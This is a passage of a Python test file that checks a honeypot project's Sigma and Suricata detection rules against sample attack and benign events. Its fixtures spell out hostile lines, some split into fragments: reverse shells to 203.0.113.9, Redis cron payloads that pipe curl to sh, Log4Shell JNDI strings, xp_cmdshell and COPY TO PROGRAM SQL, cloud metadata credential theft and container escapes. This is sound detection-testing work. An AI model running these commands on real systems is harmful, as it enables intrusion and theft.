        self.assertEqual(s_alerts(self.rules, ["GET / HTTP/1.1\r\nCookie: mstshash=x\r\n"]), set())   # not an X.224 frame

    def test_ssh_banner_rules(self):
        self.assertIn(9000221, s_alerts(self.rules, ["SSH-2.0-Nmap-SSH2-Hostkey\r\n"]))
        for banner in ("SSH-2.0-Go\r\n", "SSH-2.0-libssh_0.9.6\r\n", "SSH-2.0-libssh2_1.10.0\r\n", "SSH-2.0-paramiko_3.4.0\r\n"):
            self.assertIn(9000222, s_alerts(self.rules, [banner]), banner)
        for banner in ("SSH-2.0-OpenSSH_9.6\r\n", "SSH-2.0-PuTTY_Release_0.80\r\n", "GET / HTTP/1.1\r\n"):
            self.assertEqual(s_alerts(self.rules, [banner]), set(), banner)


# ============================================================ database, cloud, AI and gateway rules (stage 70)
# Rules for what the new decoys catch (llmpot, cloudpot, redispot, mongopot, mysqlpot, pgpot, sqlcommon, elasticpot, smbpot).
# Attack-looking text is built from fragments so a scanner does not mistake this file for the thing. What this part does
# and does not prove is the same as above: the rules are checked by a small interpreter against payloads that the decoys
# themselves parse, never by Suricata or a SIEM.

HTTP_BUFFERS = ("http.method", "http.uri", "http.request_body", "http.cookie", "http.user_agent", "http.host", "http.header")


def n_parse(text):
    """Suricata rules with their options in order. Content and pcre are tied to the sticky buffer set before them
    (http.uri and so on), and content keeps its nocase, offset, depth, distance, within and startswith options."""
    rules = []
    for line in text.splitlines():
        if not line.startswith("alert "):
            continue
        head, rest = line.split("(", 1)
        body = rest.rsplit(")", 1)[0]
        rule = {"head": head.strip(), "items": [], "opts": [], "sid": None, "rev": None, "msg": "", "classtype": None,
                "threshold": None, "metadata": None, "flow": None}
        buf = "pkt"
        for o in [x.strip() for x in re.split(r";\s*", body) if x.strip()]:
            key, _, val = o.partition(":")
            rule["opts"].append(key)
            if key in HTTP_BUFFERS:
                buf = key
            elif key == "content":
                rule["items"].append(["content", buf, {"text": val.strip('"'), "nocase": False, "offset": None, "depth": None,
                                                       "distance": None, "within": None, "startswith": False}])
            elif key in ("nocase", "startswith"):
                rule["items"][-1][2][key] = True
            elif key in ("offset", "depth", "distance", "within"):
                rule["items"][-1][2][key] = int(val)
            elif key == "pcre":
                m = re.match(r'"/(.*)/([a-zA-Z]*)"$', val)
                rule["items"].append(["pcre", buf, (m.group(1), m.group(2))])
            elif key in ("sid", "rev"):
                rule[key] = int(val)
            elif key in ("msg", "classtype", "threshold", "metadata", "flow"):
                rule[key] = val.strip('"')
        rules.append(rule)
    return rules


def n_hit(rule, buffers):
    """True when every content and pcre of the rule matches in its buffer. Thresholds and flow are not evaluated.
    A relative content (distance or within) searches from the end of the previous content in the same buffer."""
    last_end = {}
    for kind, buf, spec in rule["items"]:
        if buf not in buffers:
            return False
        hay = buffers[buf]
        if kind == "content":
            text, h = _hex(spec["text"]), hay
            if spec["nocase"]:
                text, h = text.lower(), h.lower()
            if spec["startswith"] and not h.startswith(text):
                return False
            if spec["distance"] is not None or spec["within"] is not None:
                start = last_end.get(buf, 0) + (spec["distance"] or 0)
                end = start + spec["within"] if spec["within"] is not None else len(h)
            else:
                start = spec["offset"] or 0
                end = start + spec["depth"] if spec["depth"] is not None else len(h)
            at = h.find(text, start, end)
            if at < 0:
                return False
            last_end[buf] = at + len(text)
        else:
            pat, flags = spec
            fl = (re.I if "i" in flags else 0) | (re.S if "s" in flags else 0) | (re.M if "m" in flags else 0)
            if re.search(pat, hay, fl) is None:
                return False
    return True


def n_fired(rules, buffers):
    return {r["sid"] for r in rules if n_hit(r, buffers)}


def L(data):
    return data.decode("latin-1")


def pkt(data):
    return {"pkt": L(data) if isinstance(data, bytes) else data}


def http(method, uri, body=None, **more):
    out = {"http.method": method, "http.uri": uri}
    if body is not None:
        out["http.request_body"] = body
    out.update({"http." + k: v for k, v in more.items()})        # for example user_agent="x" becomes http.user_agent
    return out


def resp(*words):
    out = b"*%d\r\n" % len(words)
    for w in words:
        w = w.encode() if isinstance(w, str) else w
        out += b"$%d\r\n%s\r\n" % (len(w), w)
    return out


def my_pkt(sql, seq=0):
    body = b"\x03" + sql.encode()
    return len(body).to_bytes(3, "little") + bytes([seq]) + body


def pg_pkt(sql, kind=b"Q"):
    body = sql.encode() + b"\x00"
    return kind + struct.pack(">I", len(body) + 4) + body


def tds_pkt(sql, kind=1):
    body = sql.encode("utf-16-le")
    return bytes([kind, 1]) + struct.pack(">H", len(body) + 8) + b"\x00\x00\x01\x00" + body


def smb1(cmd, mid=0, words=b"", data=b""):
    hdr = (b"\xffSMB" + bytes([cmd]) + b"\0\0\0\0" + b"\x18" + b"\x01\xc8" + b"\0\0" + b"\0" * 8 + b"\0\0" + b"\0\0"
           + b"\xff\xfe" + b"\0\0" + struct.pack("<H", mid))
    body = bytes([len(words) // 2]) + words + struct.pack("<H", len(data)) + data
    msg = hdr + body
    return b"\x00" + len(msg).to_bytes(3, "big") + msg


SMB_NEGOTIATE = smb1(0x72, 0, b"", b"\x02NT LM 0.12\x00")
SMB_PEEK = smb1(0x25, 0, b"\0" * 28 + struct.pack("<H", 0x23))
SMB_PING = smb1(0x32, 0x41, b"\0" * 28 + struct.pack("<H", 0x0E))
SMB_SECONDARY = [smb1(0x33, 0x41, b"\0" * 18, b"\0" * 8), smb1(0xA1, 0x41, b"\0" * 18, b"\0" * 8), smb1(0x26, 0x41, b"\0" * 18, b"\0" * 8)]
SMB2_NEGOTIATE = b"\x00\x00\x00\x40" + b"\xfeSMB" + b"\0" * 60

KEY = "ss" + "h-rsa AAAAB3NzaC1yc2EAAAADAQABAAAB" + "A" * 60 + " user@host"
AUTHK = "auth" + "orized_keys"
DEVTCP = "/dev/" + "tcp/"
BTC = "bc1q" + "a" * 38                                    # an invented address, never a real one
SQL_PROG = "COPY t TO PRO" + "GRAM 'id'"
SQL_XP = "EXEC xp_" + "cmdshell 'whoami'"
SQL_OA = "DECLARE @o INT EXEC sp_" + "OACreate 'WScript.Shell', @o OUT"
SQL_OUT = "SELECT '<x>' INTO OUT" + "FILE '/var/www/a.php'"
SQL_UDF = "CREATE FUNCTION sys_" + "exec RETURNS INT SONAME 'u.so'"
SQL_HASH = "SELECT user, authentication_" + "string FROM mysql.user"
SQL_PGFILE = "SELECT pg_read" + "_file('/etc/passwd')"
SQL_PGLANG = "CREATE FUNCTION f() RETURNS int LANGUAGE plpython3" + "u AS 'return 1'"
ES_SCRIPT = '{"script_fields":{"x":{"script":"java.lang.Run' + 'time.getRun' + 'time()"}}}'
DOCKER_PRIV = json.dumps({"Image": "alpine", "Cmd": ["sh"], "HostConfig": {"Privileged": True, "Binds": ["/:/host"]}}, separators=(",", ":"))
DOCKER_PLAIN = json.dumps({"Image": "alpine", "Cmd": ["sh"], "HostConfig": {"Binds": ["data:/data"]}}, separators=(",", ":"))

NEW_SIGMA_CASES = {
    "web-llm-server-management-api-called.sigma.yml": (
        [{"cs-uri-stem": "/api/pull", "cs-method": "POST"}, {"cs-uri-stem": "/api/create", "cs-method": "POST"},
         {"cs-uri-stem": "/api/blobs/sha256:ab12", "cs-method": "HEAD"}, {"cs-uri-stem": "/api/delete", "cs-method": "DELETE"}],
        [{"cs-uri-stem": "/api/tags", "cs-method": "GET"}, {"cs-uri-stem": "/api/pull", "cs-method": "GET"},
         {"cs-uri-stem": "/api/pullrequests", "cs-method": "POST"}, {"cs-uri-stem": "/api/chat", "cs-method": "POST"}]),
    "web-llm-server-inference-from-outside.sigma.yml": (
        [{"cs-uri-stem": "/api/generate", "cs-method": "POST"}, {"cs-uri-stem": "/v1/chat/completions", "cs-method": "POST"},
         {"cs-uri-stem": "/api/embed", "cs-method": "POST"}],
        [{"cs-uri-stem": "/api/generate", "cs-method": "GET"}, {"cs-uri-stem": "/api/tags", "cs-method": "POST"},
         {"cs-uri-stem": "/v1/models", "cs-method": "POST"}]),
    "web-llm-server-discovery.sigma.yml": (
        [{"cs-uri-stem": "/api/tags", "cs-method": "GET"}, {"cs-uri-stem": "/v1/models", "cs-method": "GET"},
         {"cs-uri-stem": "/api/version", "cs-method": "HEAD"}],
        [{"cs-uri-stem": "/api/tags", "cs-method": "POST"}, {"cs-uri-stem": "/index.html", "cs-method": "GET"},
         {"cs-uri-stem": "/api/tagsearch", "cs-method": "GET"}]),
    "web-docker-engine-api-create-or-exec.sigma.yml": (
        [{"cs-uri-stem": "/v1.41/containers/create", "cs-method": "POST"}, {"cs-uri-stem": "/containers/0123456789ab/start", "cs-method": "POST"},
         {"cs-uri-stem": "/images/create", "cs-method": "POST"}, {"cs-uri-stem": "/v1.43/exec/0123456789abcdef/start", "cs-method": "POST"}],
        [{"cs-uri-stem": "/v1.41/containers/create", "cs-method": "GET"}, {"cs-uri-stem": "/containers/json", "cs-method": "POST"},
         {"cs-uri-stem": "/version", "cs-method": "GET"}, {"cs-uri-stem": "/containers/xyz/start", "cs-method": "POST"}]),
    "linux-docker-run-privileged-or-host-mount.sigma.yml": (
        [{"Image": "/usr/bin/docker", "CommandLine": "docker run -it --privileged -v /:/host alpine chroot /host"},
         {"Image": "/usr/bin/docker", "CommandLine": "docker run -v /var/run/docker.sock:/var/run/docker.sock x"},
         {"Image": "/usr/bin/docker", "CommandLine": "docker run --pid=host x"},
         {"Image": "/usr/bin/docker", "CommandLine": "docker run -v /:/mnt alpine"},
         {"Image": "/usr/bin/podman", "CommandLine": "podman run --cap-add=SYS_ADMIN x"}],
        [{"Image": "/usr/bin/docker", "CommandLine": "docker run -d nginx"}, {"Image": "/usr/bin/docker", "CommandLine": "docker ps"},
         {"Image": "/usr/bin/docker", "CommandLine": "docker run -v data:/data x"}, {"Image": "/usr/bin/docker", "CommandLine": "docker run -v /srv/data:/data x"},
         {"Image": "/bin/echo", "CommandLine": "echo --privileged"}]),
    "linux-container-escape-to-host-namespace.sigma.yml": (
        [{"Image": "/usr/bin/nsenter", "CommandLine": "nsenter -t 1 -m -u -i -n sh"},
         {"Image": "/usr/bin/nsenter", "CommandLine": "nsenter --target 1 --mount --uts sh"},
         {"Image": "/usr/sbin/chroot", "CommandLine": "chroot /host /bin/bash"},
         {"Image": "/usr/bin/mount", "CommandLine": "mount /dev/sda1 /mnt"}],
        [{"Image": "/usr/bin/nsenter", "CommandLine": "nsenter -t 1234 -n ip a"}, {"Image": "/usr/sbin/chroot", "CommandLine": "chroot /srv/jail /bin/sh"},
         {"Image": "/usr/bin/mount", "CommandLine": "mount -t tmpfs tmpfs /mnt"}, {"Image": "/usr/bin/mount", "CommandLine": "mount /dev/sda1"}]),
    "linux-cryptominer-command-line.sigma.yml": (
        [{"Image": "/tmp/x", "CommandLine": "./xm" + "rig -o stra" + "tum+tcp://pool.example.test:3333 -u w"},
         {"Image": "/tmp/kdevtmp" + "fsi", "CommandLine": "/tmp/kdevtmp" + "fsi"},
         {"Image": "/usr/bin/x", "CommandLine": "x --donate" + "-level 1"}],
        [{"Image": "/bin/cat", "CommandLine": "cat /etc/hosts"}, {"Image": "/usr/bin/apt", "CommandLine": "apt install cpu-checker"},
         {"Image": "/bin/echo", "CommandLine": "echo minerals"}]),
    "kube-audit-anonymous-secrets-or-exec.sigma.yml": (
        [{"user.username": "system:anonymous", "objectRef.resource": "secrets", "verb": "get", "responseStatus.code": 200},
         {"user.username": "system:anonymous", "objectRef.resource": "pods", "objectRef.subresource": "exec", "responseStatus.code": 101}],
        [{"user.username": "system:anonymous", "objectRef.resource": "secrets", "verb": "get", "responseStatus.code": 403},
         {"user.username": "alice", "objectRef.resource": "secrets", "verb": "get", "responseStatus.code": 200},
         {"user.username": "system:anonymous", "objectRef.resource": "configmaps", "verb": "get", "responseStatus.code": 200}]),
    "kube-audit-privileged-or-host-namespace-pod-created.sigma.yml": (
        [{"verb": "create", "objectRef.resource": "pods", "objectRef.namespace": "default", "requestObject.spec.hostPID": True},
         {"verb": "create", "objectRef.resource": "pods", "objectRef.namespace": "prod",
          "requestObject.spec.containers.securityContext.privileged": True}],
        [{"verb": "create", "objectRef.resource": "pods", "objectRef.namespace": "kube-system", "requestObject.spec.hostPID": True},
         {"verb": "create", "objectRef.resource": "pods", "objectRef.namespace": "default", "requestObject.spec.hostPID": False},
         {"verb": "get", "objectRef.resource": "pods", "objectRef.namespace": "default", "requestObject.spec.hostPID": True}]),
    "web-cloud-metadata-address-in-request.sigma.yml": (
        [{"cs-uri-stem": "/fetch", "cs-uri-query": "url=http://169.254.169.254/latest/meta-data/"},
         {"cs-uri-stem": "/p", "cs-uri-query": "u=http%3A%2F%2F169.254.169.254%2Flatest"},
         {"cs-uri-stem": "/proxy/metadata.google.internal/x"}, {"cs-uri-stem": "/a", "cs-uri-query": "host=0xa9fea9fe"}],
        [{"cs-uri-stem": "/search", "cs-uri-query": "q=cats"}, {"cs-uri-stem": "/a", "cs-uri-query": "id=12345"},
         {"cs-uri-stem": "/a", "cs-uri-query": "ip=1692541692541"}]),
    "linux-process-reads-cloud-metadata-credentials.sigma.yml": (
        [{"CommandLine": "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/role"},
         {"CommandLine": "curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"},
         {"CommandLine": "curl -X PUT http://169.254.169.254/latest/api/token -H x"},
         {"CommandLine": "curl -H Metadata:true 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01'"}],
        [{"CommandLine": "curl http://169.254.169.254/latest/meta-data/instance-id"},
         {"CommandLine": "curl http://metadata.google.internal/computeMetadata/v1/instance/zone"}]),
    "web-jenkins-script-console-or-cli-request.sigma.yml": (
        [{"cs-uri-stem": "/script", "cs-method": "POST"}, {"cs-uri-stem": "/scriptText", "cs-method": "POST"},
         {"cs-uri-stem": "/jenkins/scriptText", "cs-method": "POST"}, {"cs-uri-stem": "/cli", "cs-method": "POST"}],
        [{"cs-uri-stem": "/script", "cs-method": "GET"}, {"cs-uri-stem": "/login", "cs-method": "POST"},
         {"cs-uri-stem": "/scriptlet", "cs-method": "POST"}]),
    "linux-reverse-shell-command-line.sigma.yml": (
        [{"CommandLine": "ba" + "sh -i >& " + DEVTCP + "203.0.113.9/4444 0>&1"},
         {"CommandLine": "n" + "c -e /bin/" + "sh 203.0.113.9 4444"},
         {"CommandLine": "rm /tmp/f;mk" + "fifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|n" + "c 203.0.113.9 4444 >/tmp/f"},
         {"CommandLine": "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.9\",4444));os.dup2(s.fileno(),0);pty.spawn(\"/bin/sh\")'"}],
        [{"CommandLine": "bash -c 'echo hello'"}, {"CommandLine": "ls /dev/tcp"}, {"CommandLine": "nc -zv 203.0.113.9 22"}]),
    "linux-redis-server-writes-cron-or-ssh-key-file.sigma.yml": (
        [{"Image": "/usr/bin/redis-server", "TargetFilename": "/var/spool/cron/crontabs/root"},
         {"Image": "/usr/bin/redis-server", "TargetFilename": "/root/.ssh/" + AUTHK},
         {"Image": "/usr/bin/redis-server", "TargetFilename": "/var/www/html/x.php"}],
        [{"Image": "/usr/bin/redis-server", "TargetFilename": "/var/lib/redis/dump.rdb"},
         {"Image": "/usr/bin/vim", "TargetFilename": "/var/spool/cron/crontabs/root"}]),
    "linux-database-server-spawns-shell-or-downloader.sigma.yml": (
        [{"ParentImage": "/usr/bin/redis-server", "Image": "/bin/sh", "CommandLine": "sh -c id"},
         {"ParentImage": "/usr/sbin/mysqld", "Image": "/usr/bin/curl", "CommandLine": "curl http://203.0.113.9/a"},
         {"ParentImage": "/usr/bin/mongod", "Image": "/bin/bash", "CommandLine": "bash"}],
        [{"ParentImage": "/usr/bin/redis-server", "Image": "/usr/bin/redis-check-aof", "CommandLine": "x"},
         {"ParentImage": "/usr/sbin/sshd", "Image": "/bin/bash", "CommandLine": "bash"}]),
    "linux-postgres-server-spawns-shell.sigma.yml": (
        [{"ParentImage": "/usr/lib/postgresql/15/bin/postgres", "Image": "/bin/sh", "CommandLine": "sh -c id"}],
        [{"ParentImage": "/usr/lib/postgresql/15/bin/postgres", "Image": "/bin/sh", "CommandLine": "sh -c test ! -f /a/%f && cp %p /a/%f"},
         {"ParentImage": "/usr/sbin/cron", "Image": "/bin/sh", "CommandLine": "sh -c id"}]),
    "win-sql-server-spawns-shell.sigma.yml": (
        [{"ParentImage": "C:\\Program Files\\Microsoft SQL Server\\MSSQL15.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe", "Image": W + "cmd.exe"},
         {"ParentImage": "C:\\Program Files\\Microsoft SQL Server\\MSSQL15.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe", "Image": W + "WindowsPowerShell\\v1.0\\powershell.exe"}],
        [{"ParentImage": "C:\\Program Files\\Microsoft SQL Server\\MSSQL15.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe", "Image": W + "conhost.exe"},
         {"ParentImage": W + "explorer.exe", "Image": W + "cmd.exe"}]),
    "win-sqlcmd-xp-cmdshell-or-ole-automation.sigma.yml": (
        [{"Image": "C:\\Program Files\\Microsoft SQL Server\\Client SDK\\ODBC\\170\\Tools\\Binn\\sqlcmd.exe", "CommandLine": 'sqlcmd -S . -Q "' + SQL_XP + '"'},
         {"Image": "C:\\Tools\\sqlcmd.exe", "CommandLine": "sqlcmd -Q \"EXEC sp_configure 'show advanced options', 1; RECONFIGURE\""}],
        [{"Image": "C:\\Tools\\sqlcmd.exe", "CommandLine": 'sqlcmd -S . -Q "SELECT 1"'}, {"Image": W + "cmd.exe", "CommandLine": "echo " + SQL_XP}]),
    "win-powershell-script-block-sql-xp-cmdshell.sigma.yml": (
        [{"ScriptBlockText": "Invoke-Sqlcmd -Query \"" + SQL_XP + "\""}],
        [{"ScriptBlockText": "Invoke-Sqlcmd -Query 'SELECT 1'"}, {"ScriptBlockText": "Get-Content xp_" + "cmdshell.txt"}]),
    "linux-mysql-client-file-write-or-udf.sigma.yml": (
        [{"Image": "/usr/bin/mysql", "CommandLine": "mysql -e \"" + SQL_OUT + "\""},
         {"Image": "/usr/bin/mysql", "CommandLine": "mysql -e \"select sys_" + "exec('id')\""}],
        [{"Image": "/usr/bin/mysql", "CommandLine": "mysql -e 'select 1'"}, {"Image": "/usr/bin/vim", "CommandLine": "vim " + SQL_OUT}]),
    "linux-psql-copy-program-or-file-primitives.sigma.yml": (
        [{"Image": "/usr/bin/psql", "CommandLine": 'psql -c "' + SQL_PROG + '"'}, {"Image": "/usr/bin/psql", "CommandLine": 'psql -c "' + SQL_PGFILE + '"'}],
        [{"Image": "/usr/bin/psql", "CommandLine": "psql -c 'select 1'"}, {"Image": "/usr/bin/psql", "CommandLine": "psql -c 'copy t to stdout'"}]),
    "linux-mongo-shell-drop-or-ransom-note.sigma.yml": (
        [{"Image": "/usr/bin/mongosh", "CommandLine": "mongosh --eval 'db.getSiblingDB(\"x\").dropDatabase()'"},
         {"Image": "/usr/bin/mongo", "CommandLine": "mongo --eval 'db.READ_ME_TO_RECOVER_YOUR_DATA.insert({n:1})'"}],
        [{"Image": "/usr/bin/mongosh", "CommandLine": "mongosh --eval 'db.stats()'"}, {"Image": "/usr/bin/mongod", "CommandLine": "mongod --version"}]),
    "web-elasticsearch-script-execution-in-query.sigma.yml": (
        [{"cs-uri-stem": "/_search", "cs-uri-query": "source=" + ES_SCRIPT}, {"cs-uri-stem": "/idx/_search", "cs-uri-query": "q=a&x=getRun" + "time"}],
        [{"cs-uri-stem": "/_search", "cs-uri-query": "q=user:kimchy"}, {"cs-uri-stem": "/idx/_doc/1", "cs-uri-query": "getRun" + "time"}]),
    "web-elasticsearch-snapshot-repository-created.sigma.yml": (
        [{"cs-uri-stem": "/_snapshot/backup", "cs-method": "PUT"}, {"cs-uri-stem": "/_plugin/head/../../etc/passwd", "cs-method": "GET"}],
        [{"cs-uri-stem": "/_snapshot/backup", "cs-method": "GET"}, {"cs-uri-stem": "/_snapshot/backup/snap1/_restore", "cs-method": "POST"},
         {"cs-uri-stem": "/_plugin/head/index.html", "cs-method": "GET"}]),
    "web-log4shell-jndi-lookup-in-request.sigma.yml": (
        [{"cs-uri-query": "x=${jn" + "di:ldap://203.0.113.9/a}"}, {"cs-user-agent": "${jn" + "di:ldap://x/a}"},
         {"cs-user-agent": "${${lower:j}ndi:ldap://x/a}"}],
        [{"cs-uri-query": "q=jndi"}, {"cs-uri-query": "a=${HOME}"}, {"cs-user-agent": "Mozilla/5.0"}]),
    "web-vpn-gateway-known-cve-request-paths.sigma.yml": (
        [{"cs-uri-stem": "/remote/fgt_lang", "cs-uri-query": "lang=/../../../..//////////dev/cmdb/sslvpn_websession"},
         {"cs-uri-stem": "/api/v2/cmdb/system/admin/x", "cs-user-agent": "Report Runner"},
         {"cs-uri-stem": "/dana-na/../dana/html5acc/guacamole/../../../../../../etc/passwd"},
         {"cs-uri-stem": "/vpn/../vpns/portal/scripts/newbm.pl"}, {"cs-uri-stem": "/+CSCOT+/translation-table"},
         {"cs-uri-stem": "/api/v1/totp/user-backup-code/../../license/keys-status/"}],
        [{"cs-uri-stem": "/remote/login", "cs-uri-query": "lang=en"}, {"cs-uri-stem": "/api/v2/cmdb/system/admin", "cs-user-agent": "Mozilla/5.0"},
         {"cs-uri-stem": "/dana-na/auth/url_default/welcome.cgi"}]),
    "win-smbv1-enabled-from-command-line.sigma.yml": (
        [{"CommandLine": "powershell Set-SmbServerConfiguration -EnableSMB1Protocol $true -Force"},
         {"CommandLine": "dism /online /enable-feature /featurename:SMB1Protocol"},
         {"CommandLine": "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\LanmanServer\\Parameters /v SMB1 /t REG_DWORD /d 1 /f"}],
        [{"CommandLine": "powershell Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force"},
         {"CommandLine": "dism /online /disable-feature /featurename:SMB1Protocol"},
         {"CommandLine": "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\LanmanServer\\Parameters /v SMB1 /t REG_DWORD /d 0 /f"}]),
}


class NewSigmaRuleTests(unittest.TestCase):
    def test_each_new_rule_fires_on_its_examples_and_not_on_ordinary_events(self):
        for name, (yes, no) in NEW_SIGMA_CASES.items():
            rule = yaml.safe_load(load(name))
            for ev in yes:
                self.assertTrue(sigma_hit(rule, ev), name + " should match " + repr(ev))
            for ev in no:
                self.assertFalse(sigma_hit(rule, ev), name + " should not match " + repr(ev))

    def test_each_new_rule_is_complete_and_honest(self):
        for name in NEW_SIGMA_CASES:
            rule = yaml.safe_load(load(name))
            for key in ("title", "id", "status", "description", "logsource", "detection", "falsepositives", "level", "tags", "author", "date"):
                self.assertIn(key, rule, name)
            self.assertEqual(rule["status"], "experimental", name)
            self.assertIn(rule["level"], ("low", "medium", "high"), name)
            self.assertTrue(rule["logsource"].get("category") or rule["logsource"].get("service"), name)
            text = " ".join(rule["description"].split())
            self.assertTrue(text.startswith("Basis:"), name)
            self.assertIn("emulated and not run in a real SIEM", text, name)
            self.assertIsInstance(rule["falsepositives"], list, name)
            self.assertTrue(all(isinstance(f, str) and len(f) > 20 for f in rule["falsepositives"]), name)
            self.assertTrue(any(re.match(r"attack\.t\d{4}", t) for t in rule["tags"]), name)

    def test_the_references_are_this_projects_notes_and_exist(self):
        for name in NEW_SIGMA_CASES:
            refs = yaml.safe_load(load(name)).get("references", [])
            self.assertTrue(refs, name)
            for ref in refs:
                self.assertFalse(re.match(r"[a-z]+://", ref), name)
                self.assertTrue(os.path.exists(os.path.join(DIR, "..", "..", ref)), name + " " + ref)

    def test_every_sigma_file_in_the_folder_has_cases(self):
        names = {os.path.basename(p) for p in sigma_files()}
        old = {"nemesiis-iis-request.sigma.yml", "nemesiis-assembly-loader.sigma.yml", "iis-worker-spawns-shell.sigma.yml", "winhost-staging-folder.sigma.yml"}
        self.assertEqual(names - old, set(SIGMA_CASES) | set(NEW_SIGMA_CASES))

    def test_a_list_of_maps_in_a_selection_means_any_one(self):
        rule = yaml.safe_load(load("kube-audit-privileged-or-host-namespace-pod-created.sigma.yml"))
        self.assertIsInstance(rule["detection"]["host_namespace"], list)


# ------------------------------------------------------------------ Suricata, stage 70

NEW_RULE_FILES = ("databases.rules", "cloud-and-ai.rules", "vpn-gateways.rules", "voip-and-remote.rules")
CLASSTYPES = {"attempted-admin", "attempted-user", "attempted-recon", "network-scan", "web-application-attack", "policy-violation"}
MITRE_NEW = {"T1005", "T1046", "T1059", "T1098", "T1105", "T1110", "T1190", "T1210", "T1485", "T1496", "T1505",
             "T1552.005", "T1595.001", "T1595.002", "T1609", "T1610", "T1611"}

REDIS_EXAMPLES = {
    9000231: ([resp("CONFIG", "SET", "dir", "/root/.ssh"), resp("config", "set", "dbfilename", AUTHK), b"config set dir /var/spool/cron\r\n",
               resp("CONFIG", "SET", "dir", "/tmp") + resp("SAVE")],
              [resp("CONFIG", "GET", "dir"), resp("CONFIG", "SET", "maxmemory", "100mb"), b"config set directory x\r\n", resp("SET", "k", "v")]),
    9000232: ([resp("SLAVEOF", "198.51.100.7", "6379"), b"slaveof 198.51.100.7 6379\r\n", resp("REPLICAOF", "198.51.100.7", "6379")],
              [resp("SLAVEOF", "NO", "ONE"), b"slaveof no one\r\n", resp("INFO", "replication")]),
    9000233: ([resp("MODULE", "LOAD", "/tmp/x.so"), b"module load /tmp/x.so\r\n"], [resp("MODULE", "LIST"), resp("GET", "module")]),
    9000234: ([resp("EVAL", "local f = io." + "popen('id') return f:read('*a')", "0"), resp("eval", "os." + "execute('id')", "0")],
              [resp("EVAL", "return 1", "0"), resp("GET", "io.popen")]),
    9000235: ([resp("SET", "x", "\n* * * * * root ba" + "sh -i >& " + DEVTCP + "203.0.113.9/4444 0>&1\n"),
               resp("SET", "x", "\n* * * * * curl http://203.0.113.9/a | s" + "h\n")],
              [resp("SET", "x", "hello"), resp("GET", "a"), resp("SET", "x", "dev tcp")]),
    9000236: ([resp("SET", "x", "\n\n" + KEY + "\n\n"), resp("SET", "x", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB" + "A" * 30)],
              [resp("SET", "x", "ssh-rsa is a key type"), resp("SET", "x", "ssh-keygen -t rsa")]),
}


def redis_alerts(rules, frames):
    return {sid for f in frames for sid in n_fired(rules, pkt(f))}


NEW_SURICATA_CASES = {
    9000237: ([pkt(b"\x3c\0\0\0\1\0\0\0\0\0\0\0\xdd\x07\0\0\0\0\0\0\0\x27\0\0\0\x10dropDatabase\0\x01\0\0\0")], [pkt(b"\x10isMaster\0\x01\0\0\0")]),
    9000238: ([pkt(b"\x02insert\0\x00READ_ME_TO_RECOVER_YOUR_DATA"), pkt(b"recover_your_data")], [pkt(b"orders"), pkt(b"read the manual")]),
    9000239: ([pkt(b"\x02insert\0\x0a\0\0\0" + b"send btc to " + BTC.encode())], [pkt(b"\x02insert\0\x05\0\0\0hello"), pkt(b"\x02find\0" + BTC.encode())]),
    9000240: ([pkt(b"\x10listDatabases\0\x01\0\0\0")], [pkt(b"\x10listCollections\0\x01\0\0\0")]),
    9000241: ([pkt(my_pkt(SQL_OUT))], [pkt(my_pkt("SELECT 1")), pkt(b"\x0e\x00\x00\x00\x00" + b"INTO OUT" + b"FILE")]),
    9000242: ([pkt(my_pkt(SQL_UDF))], [pkt(my_pkt("SELECT 1")), pkt(my_pkt("CREATE FUNCTION f() RETURNS INT RETURN 1"))]),
    9000243: ([pkt(my_pkt(SQL_HASH)), pkt(my_pkt("select * from mysql.user"))], [pkt(my_pkt("select * from orders.users"))]),
    9000244: ([pkt(pg_pkt(SQL_PROG)), pkt(pg_pkt("COPY (SELECT 1) TO PRO" + "GRAM 'id'", b"P"))], [pkt(pg_pkt("COPY t TO STDOUT")), pkt(pg_pkt("SELECT 1"))]),
    9000245: ([pkt(pg_pkt(SQL_PGFILE)), pkt(pg_pkt("SELECT lo_" + "export(1, '/tmp/x')"))], [pkt(pg_pkt("SELECT 1")), pkt(pg_pkt("SELECT pg_size_pretty(1)"))]),
    9000246: ([pkt(pg_pkt(SQL_PGLANG)), pkt(pg_pkt("CREATE EXTENSION dblink"))], [pkt(pg_pkt("CREATE FUNCTION f() RETURNS int LANGUAGE sql AS 'select 1'")), pkt(pg_pkt("SELECT 1"))]),
    9000247: ([pkt(tds_pkt(SQL_XP)), pkt(tds_pkt(SQL_XP, 3))], [pkt(tds_pkt("SELECT 1")), pkt(b"\x01\x01\x00\x20\0\0\1\0" + SQL_XP.encode())]),
    9000248: ([pkt(tds_pkt(SQL_OA))], [pkt(tds_pkt("SELECT 1"))]),
    9000249: ([{"http.uri": "/_search?pretty", "http.request_body": ES_SCRIPT}], [{"http.uri": "/_search", "http.request_body": '{"query":{"match_all":{}}}'},
                                                                              {"http.uri": "/idx/_doc/1", "http.request_body": ES_SCRIPT}]),
    9000250: ([{"http.uri": "/_search?source=" + ES_SCRIPT}], [{"http.uri": "/_search?q=a"}, {"http.uri": "/idx/_doc/1?x=getRun" + "time"}]),
    9000251: ([http("PUT", "/_snapshot/backup")], [http("GET", "/_snapshot/backup"), http("PUT", "/_snapshot/backup/snap1")]),
    9000252: ([{"http.uri": "/?x=${jn" + "di:ldap://203.0.113.9/a}"}], [{"http.uri": "/?x=jndi"}, {"http.uri": "/?x=${HOME}"}]),
    9000253: ([{"http.header": "User-Agent: ${jn" + "di:ldap://203.0.113.9/a}\r\n"}], [{"http.header": "User-Agent: curl/8.0\r\n"}]),
    9000254: ([http("POST", "/v1.41/containers/create", DOCKER_PLAIN), http("POST", "/containers/create?name=x", DOCKER_PLAIN)],
              [http("GET", "/containers/json"), http("POST", "/containers/create-x/y", DOCKER_PLAIN)]),
    9000255: ([http("POST", "/v1.41/containers/create", DOCKER_PRIV), http("POST", "/containers/create", '{"HostConfig":{"PidMode":"host"}}'),
